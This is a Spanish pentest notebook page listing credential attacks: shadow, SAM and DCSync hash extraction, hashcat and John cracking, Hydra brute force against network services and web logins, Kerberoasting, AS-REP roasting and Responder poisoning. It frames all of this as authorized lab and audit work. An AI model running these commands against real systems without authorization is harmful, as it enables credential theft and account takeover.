---
tags: [passwords, hashcat, john, hydra, hashes, pentest]
---

# 08 - Contrasenas Hashes y Cracking

Solo con **autorización explícita** sobre hashes/servicios propios o del scope. Ver [[00-INDEX/INDEX|Scope y autorización]].

## Identificación de hashes

```sh
hashid -m '$6$salt$hash...'
hash-identifier
# Formatos rápidos:
# md5:          32 hex
# sha1:         40 hex
# sha256:       64 hex
# NTLM:         aad3b435b51404eeaad3b435b51404ee:<16 hex>
# crypt SHA-512: $6$salt$hash
# crypt SHA-256: $5$salt$hash
# bcrypt:       $2a$/$2b$/$2y$
# Linux `/etc/shadow`: USER:$6$...:... (ver awk -F: '{print $1,$2}' /etc/shadow)
```

## Extracción de hashes (lab / sistemas autorizados)

```sh
sudo cat /etc/shadow | grep -v '^\*\|^!'
sudo unshadow /etc/passwd /etc/shadow > hashes.txt
john --format=crypt hashes.txt
# Windows (lab propio / post-exploitation autorizado)
impacket-secretsdump 'DOMAIN/USER:PASSWORD@DC_IP' -just-dc-ntlm
reg save HKLM\SAM sam.save && reg save HKLM\SYSTEM system.save
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

## Hashcat: modos y ejemplos

```sh
hashcat -I                            # dispositivos / OpenCL
hashcat --example-hashes | less
hashcat -b                            # benchmark

# Diccionario (-a 0)
hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt -o cracked.txt
hashcat -m 500 -a 0 md5.txt rockyou.txt
hashcat -m 3200 -a 0 bcrypt.txt rockyou.txt
hashcat -m 1800 -a 0 sha512crypt.txt rockyou.txt
# Mostrar resultados
hashcat -m 1000 ntlm.txt --show

# Combo (-a 1: wordlist1 + wordlist2)
hashcat -m 1000 -a 1 hashes.txt users.txt pass.txt
# Reglas (-a 0 con -r)
hashcat -m 1000 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule
# Brute force / máscara (-a 3)
hashcat -m 1000 -a 3 hashes.txt '?u?l?l?l?l?d?d'
hashcat -m 1000 -a 3 hashes.txt ?a?a?a?a?a?a --increment
# Híbrido (-a 6 diccionario + máscara, -a 7 máscara + diccionario)
hashcat -m 1000 -a 6 hashes.txt rockyou.txt '?d?d?d?d'
# Sesiones / restore / performance
hashcat -m 1000 hashes.txt rockyou.txt -w 3 --session lab1
hashcat --session lab1 --restore
# Convertir NTLM a LM/NetNTLMv2 y Kerberos
hashcat -m 5600 netntlmv2.txt rockyou.txt -r best64.rule
hashcat -m 18200 asrep.txt rockyou.txt
hashcat -m 13100 kerberos5.txt rockyou.txt
```

## John the Ripper (Jumbo)

```sh
john --list=formats | grep -iE 'ntlm|crypt|sha512'
john hashes.txt
john --format=NT hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt --rules hashes.txt
john --format=crypt --wordlist=rockyou.txt shadow.txt
john --incremental hashes.txt
john --show hashes.txt
john --status
# Crear wordlist personalizada
john --wordlist=site-words.txt --rules --stdout > mutadas.txt
```

## Hydra: servicios y formularios

```sh
hydra -l USER -P pass.txt ssh://TARGET
hydra -L users.txt -P pass.txt ftp://TARGET
hydra -l admin -P pass.txt rdp://TARGET
hydra -l USER -P pass.txt smb://TARGET
hydra -l USER -P pass.txt mysql://TARGET
hydra -l USER -P pass.txt postgres://TARGET
hydra -l USER -P pass.txt redis://TARGET
hydra -l USER -P pass.txt -M imap TARGET
hydra -c 1 -s 443 https-post-form://TARGET/login:'user=^USER^&pass=^PASS^':F=Invalid
# Opciones útiles: -t hilos, -W waited, -f parar al encontrar, -vV detalle,
# -e nsr (null, same, reverse), -o salida.txt
```

## Wordlists y reglas

```sh
/usr/share/wordlists/rockyou.txt
/usr/share/seclists/Passwords/Leaked-Databases/
/usr/share/seclists/Passwords/Common-Credentials/
/usr/share/hashcat/rules/
cewl -d 3 -w words.txt http://TARGET/
python3 -c "print('\n'.join(f'Password{i}!' for i in range(2020,2027)))" > custom.txt
sort -u words.txt -o words.txt
```

## Kerberos / AD (autorizado)

```sh
# Kerberoasting → obtención de TGS + hashcat -m 13100
impacket-GetUserSPNs 'DOMAIN/USER:PASSWORD' -dc-ip DC_IP -request -outputfile spns.txt
hashcat -m 13100 spns.txt rockyou.txt

# AS-REP Roasting → hashcat -m 18200
impacket-GetNPUsers 'DOMAIN/' -usersfile users.txt -dc-ip DC_IP -no-pass -format hashcat
# DCSync (requiere privilegios de replicación)
impacket-secretsdump 'DOMAIN/USER:PASSWORD@DC_IP' -just-dc
# Responder (lab aislado)
sudo responder -I eth0 -wrf
```

## Note

## ¿Para qué sirve cada comando?

### Identificación y extracción

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `hashid -m '<hash>'` / `hash-identifier` | Detecta el **algoritmo** y el modo de Hashcat (`-m`) | `1000`=NTLM, `500`=MD5, `1800`=sha512crypt, `3200`=bcrypt, `5600`=NetNTLMv2, `13100`=Kerberos TGS, `18200`=AS-REP |
| `unshadow /etc/passwd /etc/shadow > hashes.txt` | Combina ambos archivos en el formato que espera John/Hashcat para crypt | Requiere root y autorización |
| `john --format=crypt hashes.txt` | Fuerza el formato de hashes de `/etc/shadow` | Evita autodetección fallida |
| `impacket-secretsdump 'DOM/USER:PASS@DC_IP' -just-dc-ntlm` | Extrae hashes NTLM del dominio vía DCSync | Solo con derechos de replicación y permiso |
| `reg save HKLM\SAM / SYSTEM` + `secretsdump -sam -system LOCAL` | Exporta hives y los analiza **offline** | Evita tocar LSASS en vivo |
| `pypykatz lsa minidump lsass.dmp` | Parsea un dump de LSASS sin Mimikatz | Analiza credenciales cacheadas/kerberos |

### Hashcat: modos de ataque

| Flag / comando | Para qué sirve | Detalle |
|---|---|---|
| `hashcat -I` / `-b` | Lista dispositivos OpenCL/CUDA / ejecuta benchmark | Comprobar que detecta la GPU |
| `-a 0` (**Dictionary**) | Prueba cada palabra de un diccionario | Base de casi todos los ataques |
| `-a 1` (**Combinator**) | Concatena palabra de lista A + palabra de lista B | `users.txt` + `pass.txt` — útil para cuentas con la clave = usuario |
| `-a 3` (**Brute-force / Mask**) | Prueba todas las combinaciones según una máscara | `?u` mayúscula, `?l` minúscula, `?d` dígito, `?a` todo; `--increment` prueba longitudes crecientes |
| `-a 6` / `-a 7` (**Hybrid**) | Diccionario + máscara / máscara + diccionario | `rockyou.txt` + `?d?d` para claves tipo `verano2024` |
| `-r best64.rule` / `rockyou-30000.rule` | Aplica **reglas de mutación** (mayúsculas, números, sufijos) | Multiplica la cobertura del diccionario sin agrandarlo |
| `-m 1000` / `500` / `3200` / `1800` | NTLM / MD5 / bcrypt / SHA-512 crypt | Elegir según `hashid` |
| `-m 5600` / `13100` / `18200` / `16500` | NetNTLMv2 / Kerberos TGS (Kerberoast) / AS-REP / JWT | Hashes de red y AD |
| `--show` | Muestra las contraseñas ya crackeadas en la sesión | No relanza el ataque |
| `-w 3` / `--session lab1` / `--restore` | Perfil de potencia / nombrar sesión / reanudar tras parada | Ataques largos |
| `-o cracked.txt` | Guarda `hash:contraseña` en archivo | Evidencia (con `REDACTED` en reportes) |

### John, Hydra y wordlists

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `john --wordlist=... --rules hashes.txt` | Diccionario + reglas de mutación integradas | Alternativa a Hashcat cuando no hay GPU |
| `john --incremental` | Brute-force inteligente por frecuencia de caracteres | Último recurso |
| `john --show` / `--status` | Muestra cracks obtenidos / progreso | Consultar resultados |
| `john --wordlist=site-words.txt --rules --stdout` | Genera wordlist mutada a partir de palabras de un sitio | Alimentar Hashcat o Hydra |
| `hydra -l USER -P pass.txt ssh://TARGET` | Fuerza bruta de contraseñas contra un servicio | `-L` lista de usuarios, `-t` hilos, `-W` espera, `-f` parar al primer acierto, `-e nsr` prueba vacía/misma/invertida |
| `hydra -c 1 -s 443 https-post-form://TARGET/login:'user=^USER^&pass=^PASS^':F=Invalid` | Fuerza bruta de **formularios web** (`^USER^`/`^PASS^`, cadena de fallo `F=`) | `-c 1` una petición por conexión |
| `ffuf -X POST -d 'user=admin&pass=FUZZ' -w rockyou.txt -fs 0` | Alternativa mediante fuzzing de parámetros | Filtrar por tamaño de respuesta |
| `cewl -d 3 -w words.txt http://TARGET/` | Genera palabra por profundidad de enlaces del sitio | Claves contextuales de la organización |
| `cupp -i` | Genera wordlists personalizadas (nombre, fecha, mascotas…) | Perfilado autorizado / concientización |
| `sort -u words.txt -o words.txt` | Elimina duplicados | Ahorra tiempo de ataque |

### Kerberos / AD (autorizado)

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `impacket-GetUserSPNs ... -request -outputfile spns.txt` | Solicita TGS de cuentas con SPN para **Kerberoasting** | `hashcat -m 13100` |
| `impacket-GetNPUsers DOMAIN/ -usersfile users.txt -no-pass` | Solicita TGT sin preauth para **AS-REP Roasting** | `hashcat -m 18200` |
| `impacket-secretsdump ... -just-dc` | DCSync completo (NTDS.dit: hashes de todo el dominio) | Requiere privilegios de replicación |
| `sudo responder -I eth0 -wrf` | Envenena LLMNR/NBT-NS/mDNS y captura NetNTLMv2 en redes de laboratorio | **Solo lab aislado**; `hashcat -m 5600` |

- Las contraseñas largas (>256 bytes) tienen un comportamiento especial en **Alpine/musl + OpenSSH sin PAM**: ver [[25-SERVICIOS-VULNERABLES/06 - SSHole CVE-2026-123158 Alpine|SSHole CVE-2026-123158]].
- En auditorías reales: limitar tasa, registrar hora de inicio/fin y no usar credenciales fuera del scope.
